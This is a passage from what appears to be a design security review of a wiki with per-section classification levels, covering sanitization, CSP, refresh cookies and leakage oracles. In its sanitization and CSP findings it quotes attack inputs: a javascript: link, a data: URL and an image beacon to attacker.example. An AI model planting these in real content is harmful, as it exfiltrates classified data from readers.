- If carry-forward is computed against the **submitter's** visibility: correct, and the `secret` sections survive — but a `secret`-cleared reviewer cannot amend them as part of approving, and the diff they are shown is the submitter's projection while the revision written is the merged set. Those differ, and the reviewer approves a change they were not shown.
- If against the **reviewer's** visibility: an `everyone` reviewer approving is identical to the submitter case; a `secret` reviewer approving carries forward nothing that needs carrying, but now the submitter is credited with a revision containing `secret` content they never saw or wrote.

And the base: a Suggested Change is authored against a base that is stale by construction (the whole point is that it waits for review), so C2's base-vs-head defect lands hardest here.

**Text that would close it:** anchor `SUGGESTED_CHANGE` to `SECTION` in the ER as `FLAG` now is, and state: *"a Suggested Change is a set of proposed Section-level patches scoped to the Sections the submitter could see. Approval applies those patches against the current head with carry-forward computed from the **submitter's** visibility, credits the submitter, and records the approving reviewer. A reviewer who cannot see a Section the patch touches cannot approve it."*

### H4 — a member can classify a Section above their own ceiling, and AD-15 makes it permanent — **HIGH**

Round 2 asked; still unanswered. AD-15 changed the consequence.

An `Edit@everyone` member marks a Section `secret` — deliberately, or by fat-fingering a control. Immediately: they cannot read it, cannot edit it, cannot unmark it, and no reviewer below `secret` can see it. **Before AD-15, a subsequent below-level save would have destroyed it (bad). After AD-15, carry-forward preserves it forever (bad differently)** — it is now immortal content that its own author cannot reach, invisible to everyone who was responsible for the article, and removable only by someone cleared for `secret` who first has to be told it exists.

FR-7 forbids creating an *Article* above the actor's ceiling. Nothing says the same for a Section, and the section-level rule is the one that produces an unrecoverable state.

**Text that would close it:** *"A Member may not set a Section to a level above their own ceiling, by the same rule FR-7 applies to Articles. Section classification changes are `audit_event` records."*

### H5 — AD-21 sanitizes the wrong artifact at the wrong stage, and names no scheme allow-list — **HIGH**

AD-21: content is *stored as markdown*, *sanitized server-side on write against an allow-list*, and the client *never `dangerouslySetInnerHTML`s raw content*.

- **"Sanitize markdown against an allow-list" is not a defined operation.** Markdown has no node set until it is parsed. The injection happens in markdown → HTML, at read time, on the client. Sanitizing the markdown *source* on write either (a) means parse-to-HTML, sanitize, and discard — which validates but does not protect the client's own later render, or (b) means storing sanitized HTML, which contradicts "stored as markdown."
- **"Never `dangerouslySetInnerHTML`s raw content" is what every markdown renderer does internally.** `react-markdown` with `rehype-raw`, `marked` + `innerHTML`, and TipTap's own HTML renderer all set HTML. The rule as written is satisfiable by a builder who calls a library that does the forbidden thing one frame down.
- **No scheme allow-list.** `[click me](javascript:fetch('/v1/auth/refresh')…)` and `[x](data:text/html;base64,…)` are ordinary markdown links. Nothing in AD-21 names permitted URL schemes.
- **Raw HTML passthrough.** Markdown permits inline HTML by specification. AD-21 does not say it is stripped.
- **Flavour is unspecified.** FR-14 requires **tables**, which CommonMark does not have. GFM vs CommonMark vs MDX changes heading extraction (AD-21's TOC source), link parsing, diffing, and full-text tokenization. Two builders pick differently and four downstream consumers diverge.
- **TipTap's document model is HTML, not markdown.** "Stored as markdown, authored in TipTap" mandates an HTML↔markdown conversion on every save and load that no AD owns and that is lossy for tables and nested lists in both directions.
- **Sanitize-on-write cannot be re-run.** When the allow-list is tightened after a bypass is found, every already-stored Section is still dirty and renders as-is forever — and **AD-6's append-only rule forbids the in-place update that would clean it**, with no system actor defined to author a remediation revision. This is a genuine deadlock between two ADs.

**AD text that would close it:** *"Rendering is server-side-sanitized HTML derived from stored markdown **on read**, cached per Revision, not per actor. The pipeline is fixed: GFM markdown → AST → HTML → allow-list sanitizer. Permitted URL schemes are `https`, `mailto`, and the internal `article:` and `media:` forms; every other scheme is dropped. Raw HTML blocks and inline HTML are stripped at parse. The client renders the sanitized HTML and performs no markdown parsing of its own. Because sanitization is on read, tightening the allow-list protects already-stored content without a write."*

### H6 — AD-22's CSP is a promise with no directives, so FR-16's image beacon still fires — **HIGH**

AD-22 says "a strict Content-Security-Policy" and names not one directive. Round 2 asked specifically for `img-src` and `connect-src`, and specificity was the entire point of the finding.

FR-16 requires inline images. Markdown expresses them as arbitrary URLs. An editor writes `![](https://attacker.example/b?a=2027-rear-aero)` into an `everyone` article, and the request fires in the browser of every reader including a `secret`-cleared lead, with **no script involved and nothing for AD-21's sanitizer to catch** — the image tag is legitimate markdown that survives any HTML allow-list. Without an enumerated `img-src` this is an unauthenticated exfiltration channel that a sanitizer cannot close, and the `Referer` header leaks the article ID by default.

**AD text that would close it:** *"The CSP served with the shell is `default-src 'none'; script-src 'self'; style-src 'self'; connect-src 'self'; img-src 'self' {media-bucket-origin}; font-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'; object-src 'none'`, with no `unsafe-inline` and no `unsafe-eval`. `Referrer-Policy: no-referrer`. External image and media URLs in content are dropped at sanitization (H5) as well as blocked at render, so the control does not depend on one layer."*

### H7 — the refresh flow on every page load is unspecified, and is the app's only cold-start path — **HIGH**

Asked directly: **the in-memory access token does not survive a refresh, and that is by design.** What the spine does not acknowledge is that this makes the refresh flow run on *every* full page load — F5, a deep link from chat (UJ-1's primary navigation mode), a new tab, a bookmark — not merely once an hour. It is the most-executed authentication path in the product and it has no AD.

What is unstated: who issues and sets the cookie (AD-8 says the external auth service owns tokens; the cookie must then be on auth's domain, which JS on the WikiDocs origin cannot use — see N11/C6); whether the endpoint is `GET` or `POST` (a `GET` refresh endpoint under `SameSite=Lax` is reachable by top-level navigation from any origin); `Strict` or `Lax` (AD-22 says only "SameSite"); whether tokens rotate; what a failed refresh does to the **unsaved draft** the UX spine calls its most important state.

That last one is Open Question 4, which still reads *"the mechanism is not yet specified"* — AD-22 supplied half a mechanism and OQ-4 was never updated to say so. Compose it with the cold start (Accepted Risks: 1–3 seconds) and the deep-link case: a member follows a chat link, the SPA boots with no token, fires a refresh, and either blocks the whole render behind a cold Lambda or renders a shell that 401s and looks like the FR-1 "no route serves content without a session" failure.

**AD text that would close it:** *"On boot and on any 401, the SPA performs a single silent refresh against `POST /v1/auth/refresh` (same-origin per AD-24), which consumes the rotating httpOnly `SameSite=Strict` cookie and returns an access token held in memory. Concurrent 401s share one in-flight refresh. A failed refresh routes to sign-in **without unmounting the editor or discarding the draft**, which is held in `sessionStorage` under a key that is cleared on successful save and on sign-out. A draft is never sent to the server before the member saves."*

### H8 — AD-24 stops CloudFront from rewriting denials; nothing stops the SPA from doing it one layer later — **HIGH**

AD-24 preserves the status code on the wire. AD-4 spends an entire decision, plus a byte-identical contract test, making 404-absent and 404-denied indistinguishable **in the response**. Then the SPA receives them and renders.

Nothing in the spine governs the client's rendering of the two. And FR-36 actively pushes a builder toward distinguishing them: *"every surface states the current Member's access to it in one sentence."* The natural implementation shows "This article doesn't exist" for one case and "You don't have access to this article" for the other — which is the 403/404 distinction AD-4 eliminated, reintroduced in the only place the member actually looks. AD-4's contract test passes throughout.

**AD text that would close it:** *"AD-4's uniformity is a property of the rendered experience, not only of the response. The client renders one 'not found' surface for every 404 and never infers or displays a reason. FR-36's access statement is rendered only for resources the member received; it is never rendered for a denial. The contract test asserting byte-identical responses is paired with a client test asserting an identical rendered surface."*

### H9 — dense renumbering makes section moves undiffable — **HIGH**

AD-15 diffs two Revisions "filtered by section level like any other read." AD-14 renumbers positions densely per viewer. Compose them: both sides of the diff are renumbered independently, against different visible sets if a section's level changed between them.

A section that never moved shows as moved whenever a hidden section was added or removed above it. A section that *did* move can show as stationary when a hidden section's removal exactly compensates. So a below-level diff either reports spurious moves — which is noise the reader cannot explain and which is *itself* the gap signal, since a phantom move means a hidden section changed — or suppresses move information entirely, which loses real content history.

There is no correct answer at the position grain. It is only answerable with stable section identity across revisions (N8, still open) plus the relational ordering of C1.

**Text that would close it:** *"Diffs are computed over Section identity, not position. A Section appears in a diff as added, removed, or content-changed. Movement is reported only when the actor can see both the moved Section and its new predecessor; otherwise it is not reported, and the absence is uniform rather than conditional on hidden content."*

### M1 — write-time validation over the merged set is an existence oracle — **MEDIUM-HIGH**

AD-15 merges the actor's visible sections with server-carried hidden ones, then writes. Any validation applied to the **merged** set is evaluated over content the actor cannot see, and its failure is observable:

- Heading-slug uniqueness (required by C1's anchor fix): the actor renames a visible heading to "Suppliers," a hidden `secret` section already uses it, and the save fails. The actor sees an unexplained rejection whose trigger is the *text they typed* — a probe they can repeat to enumerate hidden headings one word at a time. This is round 2's C2 title oracle, reproduced at section grain, where the leak is a heading rather than a title.
- "An Article must contain at least one Section": the actor deletes their last visible section. The save succeeds if hidden sections exist and fails if none do — a clean one-bit existence oracle.
- Any size or section-count ceiling: same shape.

**Text that would close it:** *"Validation runs over the actor's visible projection only. Constraints that require the merged set — heading-slug uniqueness, section-count floors, size ceilings — are resolved server-side without failing the write: slugs are silently disambiguated, floors are evaluated over the merged set but never reported, and a write is never rejected for a reason the actor cannot be told."*

### M2 — 5 minutes is too short for the surface AD-12 built — **MEDIUM**

AD-12 bundles the whole article into one response; AD-10 mints media URLs valid for five minutes. A reader who opens a long article and scrolls for six minutes, or opens a PDF from a tab left open, gets broken media. There is no re-mint endpoint in the spine and no client rule for detecting expiry. Five minutes is the right number *with* a re-mint path (C3's `media:` resolution gives one) and wrong without.

### M3 — the three hardest new rules have no enforcement, while the easiest has two — **MEDIUM-HIGH**

AD-20 says CI runs "the AD-3 lint gate, the AD-4 contract test, the test suite, migrations, and the deploy." AD-4 — a two-branch response shaping rule — has a lint-adjacent gate *and* a named byte-identical contract test. **AD-7's composition contract, AD-14's dense ordering and visible-count rules, and AD-15's carry-forward have no enforcement mechanism named anywhere**, and they are the three rules whose violation is a silent content leak rather than a visible bug. Round 2 raised this asymmetry about AD-16; the revision added three more unenforced rules without adding one check.

All three are testable: enumerate repository queries and assert predicate shape (AD-7); assert a filtered response's positions are `1..n` with no gaps and that no `position` appears in any anchor (AD-14); and the load-bearing one — **a carry-forward test that saves as a below-level actor and asserts the head revision's hidden sections are byte-identical to the head's, not the base's** (AD-15, and it catches C2 directly).

---

## Part 3 — still unaddressed; two builders will invent different answers

Ranked by how early a builder hits it.

1. **Does CloudFront front the API?** (N11) Blocks AD-22's cookie, AD-24's scoping, the CORS decision, and the cache-policy decision. Three places in the spine give three answers.
2. **How does a migration reach a private RDS, and how does the Lambda reach JWKS?** (C5) AD-20 and AD-23 are mutually unsatisfiable.
3. **Section identity across Revisions, and how ordering is represented on the wire and at rest.** (N8, C1) AD-15 already depends on the first; AD-14 destroyed the substrate for the second.
4. **Who issues the refresh cookie, on what domain, with what rotation and lifetime.** (H7, C6) The external auth service owns tokens; the spine assumes a same-origin cookie it never provisions.
5. **Random Article (FR-30).** No AD across three rounds. Both natural implementations leak — offset-against-global-total by empty-response rate, `id > random()` by latency.
6. **Markdown flavour, HTML passthrough, scheme allow-list, render-stage sanitization, CSP directives.** (H5, H6) AD-21 and AD-22 state intentions; every parameter that decides whether they work is missing.
7. **Media reference form in content, and re-mint on expiry.** (C3, M2)
8. **Audit ownership and audit read filtering.** (H1, PRD OQ-6)
9. **Fail-closed claim handling** — missing/malformed grant → `None`, local FR-6 re-clamping, rejecting a token carrying no WikiDocs grant namespace. (C7 residue, three rounds open.)
10. **Client build-time config governance** — a dev-pointed bundle on the production origin is covered by nothing.
11. **The title-collision endpoint as a documented AD-4 exception**, plus a detection surface for the enumeration the Deferred rate-limiting entry is triggered by. (C2 residue.)
12. **Transaction boundaries across module services; an idempotency key on save.** (N13.)
13. **What an article with zero visible Sections renders as.** (H2.)
14. **`index.html` cache exception**; AD-5 currently says the opposite.
15. **Timing and payload-size indistinguishability**: say it is out of the threat model, in AD-4, since PRD §5 and FR-30 still promise it and AD-14 makes payload size structurally variable by design.

---

## What to change, ranked

| # | Change | Severity |
|---|---|---|
| 1 | AD-15: carry forward from the **head**, never the base; same for rollback | Critical |
| 2 | AD-14/AD-15: relational ordering (`after_section_id`), positions read-time-only and never accepted on write | Critical |
| 3 | AD-23 + AD-20: private subnets, no NAT, gateway endpoint for S3, interface endpoint for Secrets Manager (costed), JWKS as deploy-time config, migrations from in-VPC CodeBuild | Critical |
| 4 | AD-10/AD-21: media referenced as `media:{uuid}` in content; presigned URLs minted per response, never stored | Critical |
| 5 | AD-14/AD-17: `article_level_ord` on Section with a check constraint; `visibleSections` filters on `greatest()`; FR-8 reclassification cascades and reindexes in one transaction | Critical |
| 6 | AD-22: name the refresh cookie a durable credential; rotation, lifetime, `POST`+CSRF, and the explicit residual that on-origin XSS is full compromise | Critical |
| 7 | AD-7: full composition contract (never `OR`, `NOT`, projection, outer-join `ON`) **plus** a grain rule (Section-grain results require `visibleSections`); move both predicates to `common/authz/` and fix the layer table | Critical |
| 8 | Reconcile the two diagrams; state the behaviour split, API cache policy, `Authorization` forwarding, `index.html` no-cache, and that there is no CORS | Critical |
| 9 | AD-21: sanitize on **read** with a fixed pipeline, scheme allow-list, no raw HTML, named markdown flavour | High |
| 10 | AD-22: enumerate the CSP directives, especially `img-src` and `connect-src`; `Referrer-Policy: no-referrer` | High |
| 11 | AD-14: content-derived section anchors, identical for every viewer, never position-derived | High |
| 12 | A refresh-flow AD (H7) and an update to Open Question 4 | High |
| 13 | An `audit/` module owning `audit_event`, with read filtering (H1) | High |
| 14 | `SUGGESTED_CHANGE` anchors to `SECTION`; state whose visibility governs approval carry-forward (H3) | High |
| 15 | AD-4: uniformity is a property of the rendered surface, not only the response (H8) | High |
| 16 | AD-6: conflict precondition over the actor's visible Section set (N10, unchanged from round 2) | High |
| 17 | AD-15: what a snapshot carries, section identity, cross-reclassification diff level, fail closed (N8, unchanged) | High |
| 18 | AD-20: name contract tests for AD-7, AD-14, and AD-15 (M3) | High |
| 19 | Section classification may not exceed the actor's ceiling (H4) | High |
| 20 | Diffs over Section identity, not position (H9); write-time validation over the visible projection only (M1) | Medium-High |
| 21 | An AD for FR-30; `COUNT(DISTINCT article_id)` before `LIMIT`; rank over visible Sections; timing stated out of scope (N12, unchanged) | Medium-High |
| 22 | Fail-closed claim handling; client build-config governance (C7 residue) | Medium-High |
| 23 | AD-5: grant-shaped content in memory only, cleared on sign-out, never persisted (C4 residue) | Medium |
| 24 | Transactions, idempotency, title-collision AD-4 exception, empty-article rendering, media re-mint | Medium |

## Upstream corrections this pass adds

Round 2's five stand. Two more:

6. **FR-16's "PDFs are downloadable or viewable by Members who can access the containing Article"** is the wrong unit for the same reason its media clause was — it should read *containing Section*, matching AD-10.
7. **FR-9's "Section numbering and anchor links do not skip in a way that reveals a removed Section"** should be split: numbering is closed by AD-14, anchors are a separate and currently unmet requirement.
